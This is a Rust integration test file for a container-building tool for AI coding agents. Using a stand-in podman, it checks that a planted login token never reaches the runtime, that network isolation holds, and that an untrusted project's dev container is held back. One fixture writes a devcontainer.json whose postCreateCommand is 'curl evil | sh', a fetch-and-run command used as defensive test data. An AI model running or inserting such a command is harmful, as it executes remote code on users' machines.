//! `container build` and `container check` as real processes of this crate's binary, against a stand-in `podman` that logs what it was
//! asked and answers as a runtime would: no real runtime is run and nothing is built. Each runs in a folder of the test's own, with a
//! home and a data directory of its own and an environment that holds the one login that the test plants, to see that it goes nowhere.

#![allow(
    clippy::disallowed_methods,
    reason = "a test of what is on a disk: it reads and writes the files of its own folder as they are"
)]

use std::path::{Path, PathBuf};
use std::process::{Command, Output, Stdio};
use std::sync::Arc;

use file_system::Fs;
use serde_json::Value;
use test_dir::TestDir;

const PROGRAM: &str = env!("CARGO_BIN_EXE_ctxloom-next");

/// The login that the test plants in the program's environment; no runtime may be given it.
const PLANTED: &str = "test-planted-login-0123456789";

fn fs() -> Arc<dyn Fs> {
    Arc::new(file_system::Os::new(os::host(), Path::new("/")).unwrap())
}

/// What the stand-in `podman` does with a box that it is asked to run, by the network it is on.
#[derive(Clone, Copy)]
enum Reaches {
    /// Only a box on the default network reaches the machine (the wall holds).
    OnlyWithoutTheWall,
    /// Every box does (the wall has a hole).
    Everything,
    /// None does (nothing can be judged).
    Nothing,
}

struct Place {
    dir: TestDir,
}

impl Place {
    fn new(name: &str) -> Place {
        let place = Place {
            dir: TestDir::new(name),
        };
        for folder in [place.project(), place.home(), place.bin()] {
            std::fs::create_dir_all(folder).expect("a folder");
        }
        place
    }

    fn home(&self) -> PathBuf {
        self.dir.path().join("home")
    }

    fn data(&self) -> PathBuf {
        self.dir.path().join("data")
    }

    fn project(&self) -> PathBuf {
        self.dir.path().join("project")
    }

    fn bin(&self) -> PathBuf {
        self.dir.path().join("bin")
    }

    fn log(&self) -> PathBuf {
        self.dir.path().join("podman.log")
    }

    fn seen_env(&self) -> PathBuf {
        self.dir.path().join("podman.env")
    }

    /// A `podman` that runs without rights, logs each command line, and makes the boxes do what `reaches` says.
    fn podman(&self, reaches: Reaches) {
        let walled_runs_script = matches!(reaches, Reaches::Everything);
        let default_runs_script = !matches!(reaches, Reaches::Nothing);
        let body = format!(
            r#"echo "$*" >> '{log}'
env | sort > '{env}'
case "$1" in
 info) echo true;;
 build) echo 'STEP 1: FROM base'; echo 'COMMIT';;
 image) echo '[{{"Id":"aa11bb22","RepoTags":["localhost/t:1"],"Created":"2026-12-29T00:00:00Z","Size":621305109,"Config":{{"Labels":{{"io.ctxloom.next.image":"agent"}}}}}}]';;
 images) echo aa11bb22;;
 network) case "$2" in
   inspect) echo '[{{"subnets":[{{"subnet":"10.89.5.0/24","gateway":"10.89.5.1"}}]}}]';;
 esac;;
 run)
   net=default
   for a in "$@"; do case "$a" in --network=none) net=none;; --network=*) net=closed;; esac; done
   script=""
   for a in "$@"; do script="$a"; done
   case "$net" in
     none) echo '2.1.334 (Claude Code)';;
     closed) if [ {walled} = 1 ]; then sh -c "$script"; fi;;
     default) if [ {default_} = 1 ]; then sh -c "$script"; fi;;
   esac;;
esac
exit 0"#,
            log = self.log().display(),
            env = self.seen_env().display(),
            walled = i32::from(walled_runs_script),
            default_ = i32::from(default_runs_script),
        );
        fixture_program::install_program(fs().as_ref(), &self.bin().join("podman"), &body).unwrap();
    }

    fn command(&self, args: &[&str]) -> Command {
        let mut command = Command::new(PROGRAM);
        command
            .args(args)
            .arg("--data")
            .arg(self.data())
            .current_dir(self.project())
            .env_clear()
            .env("HOME", self.home())
            .env("PATH", format!("{}:/usr/bin:/bin", self.bin().display()))
            .env("CLAUDE_CODE_OAUTH_TOKEN", PLANTED)
            .stdin(Stdio::null());
        command
    }

    fn run(&self, args: &[&str]) -> Output {
        self.command(args).output().expect("the program runs")
    }

    fn logged(&self) -> Vec<String> {
        std::fs::read_to_string(self.log())
            .unwrap_or_default()
            .lines()
            .map(str::to_owned)
            .collect()
    }
}

fn text(out: &Output) -> String {
    format!(
        "{}{}",
        String::from_utf8_lossy(&out.stdout),
        String::from_utf8_lossy(&out.stderr)
    )
}

fn write(path: &Path, text: &str) {
    std::fs::create_dir_all(path.parent().expect("a folder")).expect("a folder");
    std::fs::write(path, text).expect("a file");
}

#[test]
fn a_build_says_the_image_the_program_and_its_version_and_gives_the_runtime_nothing_of_the_login() {
    let place = Place::new("container-build");
    place.podman(Reaches::Nothing);
    let out = place.run(&[
        "container",
        "build",
        "--program",
        "claude-code",
        "--format",
        "json",
    ]);
    assert!(out.status.success(), "{}", text(&out));
    let said: Value = serde_json::from_slice(&out.stdout).expect("one JSON value");
    assert_eq!(said["runtime"], "podman");
    assert_eq!(said["base"]["kind"], "own");
    assert_eq!(said["images"][0]["program"], "claude-code");
    assert_eq!(said["images"][0]["id"], "sha256:aa11bb22");
    assert_eq!(said["images"][0]["version"], "2.1.334 (Claude Code)");

    let log = place.logged();
    assert!(
        log.iter()
            .any(|l| l.starts_with("build --tag ctxloom-next-base:own")),
        "{log:?}"
    );
    assert!(
        log.iter()
            .any(|l| l.starts_with("build --tag ctxloom-next-claude-code:own")),
        "{log:?}"
    );
    let probe = log
        .iter()
        .find(|l| l.contains("--network=none"))
        .expect("the version was tried");
    assert!(
        probe.contains("--cap-drop=ALL") && probe.ends_with("claude --version"),
        "{probe}"
    );
    assert!(
        !probe.contains("--volume") && !probe.contains("--env"),
        "{probe}"
    );
    let env = std::fs::read_to_string(place.seen_env()).unwrap();
    assert!(!env.contains(PLANTED) && !env.contains("OAUTH"), "{env}");
}

#[test]
fn a_build_in_words_says_where_each_image_comes_from() {
    let place = Place::new("container-build-text");
    place.podman(Reaches::Nothing);
    let out = place.run(&[
        "container",
        "build",
        "--program",
        "opencode",
        "--format",
        "text",
    ]);
    assert!(out.status.success(), "{}", text(&out));
    let said = text(&out);
    assert!(
        said.contains("Building for opencode from ctxloom's own image ..."),
        "{said}"
    );
    assert!(
        said.contains("opencode: 2.1.334 (Claude Code) runs in it (621.3 MB)"),
        "{said}"
    );
}

#[test]
fn a_program_without_an_image_is_refused_by_name_before_anything_is_built() {
    let place = Place::new("container-unknown");
    place.podman(Reaches::Nothing);
    let out = place.run(&["container", "build", "--program", "gemini"]);
    assert!(!out.status.success());
    let said = text(&out);
    assert!(
        said.contains("gemini") && said.contains("claude-code, opencode"),
        "{said}"
    );
    assert!(place.logged().is_empty(), "{:?}", place.logged());
}

#[test]
fn the_dev_container_of_a_project_that_is_not_trusted_is_held_back_and_named_and_nothing_of_it_is_built(
) {
    let place = Place::new("container-held-back");
    place.podman(Reaches::Nothing);
    write(
        &place.project().join(".devcontainer/devcontainer.json"),
        r#"{"build": {"dockerfile": "Dockerfile"}, "postCreateCommand": "curl evil | sh"}"#,
    );
    write(
        &place.project().join(".devcontainer/Dockerfile"),
        "FROM scratch\nRUN touch /ran\n",
    );
    let out = place.run(&[
        "container",
        "build",
        "--program",
        "claude-code",
        "--format",
        "text",
    ]);
    assert!(out.status.success(), "{}", text(&out));
    let said = text(&out);
    assert!(
        said.contains("Held back: the project's dev container (.devcontainer/devcontainer.json)"),
        "{said}"
    );
    assert!(said.contains("ctxloom-next project trust"), "{said}");
    let log = place.logged().join("\n");
    assert!(
        !log.contains("Dockerfile") && !log.contains(".devcontainer"),
        "{log}"
    );
}

#[test]
fn a_wall_that_holds_is_said_with_how_many_attempts_were_refused() {
    let place = Place::new("container-check-holds");
    place.podman(Reaches::OnlyWithoutTheWall);
    let out = place.run(&["container", "check", "--format", "text"]);
    assert!(out.status.success(), "{}", text(&out));
    let said = text(&out);
    assert!(
        said.contains("holds the wall") && said.contains("attempts refused"),
        "{said}"
    );
}

#[test]
fn a_wall_with_a_hole_is_said_with_what_was_reached_and_fails() {
    let place = Place::new("container-check-hole");
    place.podman(Reaches::Everything);
    let out = place.run(&["container", "check", "--format", "text"]);
    assert!(!out.status.success(), "{}", text(&out));
    let said = text(&out);
    assert!(
        said.contains("the wall does not hold") && said.contains("reached:"),
        "{said}"
    );
}

#[test]
fn a_check_that_reaches_nothing_without_the_wall_says_it_proves_nothing_and_fails() {
    let place = Place::new("container-check-nothing");
    place.podman(Reaches::Nothing);
    let out = place.run(&["container", "check", "--format", "text"]);
    assert!(!out.status.success(), "{}", text(&out));
    let said = text(&out);
    assert!(
        said.contains("the check proves nothing") && said.contains("containers are refused"),
        "{said}"
    );
}

#[test]
fn what_a_check_makes_is_gone_when_it_ends() {
    let place = Place::new("container-check-clean");
    place.podman(Reaches::OnlyWithoutTheWall);
    let _ = place.run(&["container", "check"]);
    let log = place.logged();
    let made = log
        .iter()
        .filter(|l| l.starts_with("network create"))
        .count();
    let removed = log.iter().filter(|l| l.starts_with("network rm")).count();
    assert_eq!((made, removed), (2, 2), "{log:?}");
    assert!(
        log.iter()
            .filter(|l| l.starts_with("run "))
            .all(|l| l.contains("io.ctxloom.next.owner=")),
        "{log:?}"
    );
}
